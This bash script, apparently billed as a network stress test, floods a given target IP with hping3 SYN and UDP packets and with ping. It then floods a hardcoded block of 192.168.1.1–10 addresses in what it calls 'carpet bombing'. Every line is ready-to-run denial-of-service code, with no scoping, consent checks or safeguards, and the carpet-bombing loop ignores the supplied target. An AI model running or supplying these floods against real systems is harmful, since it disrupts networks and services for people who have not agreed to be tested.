#!/bin/bash

TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <target_ip>"
    exit 1
fi

echo "[*] Starting SYN flood test..."
sudo hping3 -S -p 80 --flood $TARGET &
sleep 5
pkill hping3

echo "[*] Starting UDP flood test..."
sudo hping3 --udp -p 53 --flood $TARGET &
sleep 5
pkill hping3

echo "[*] Starting ICMP flood test..."
ping -f -c 500 $TARGET

echo "[*] Carpet Bombing UDP Test..."
for ip in $(seq 1 10); do
    sudo hping3 --udp -p 5000 --flood 192.168.1.$ip &
done
sleep 5
pkill hping3

echo "[*] All test attacks completed."
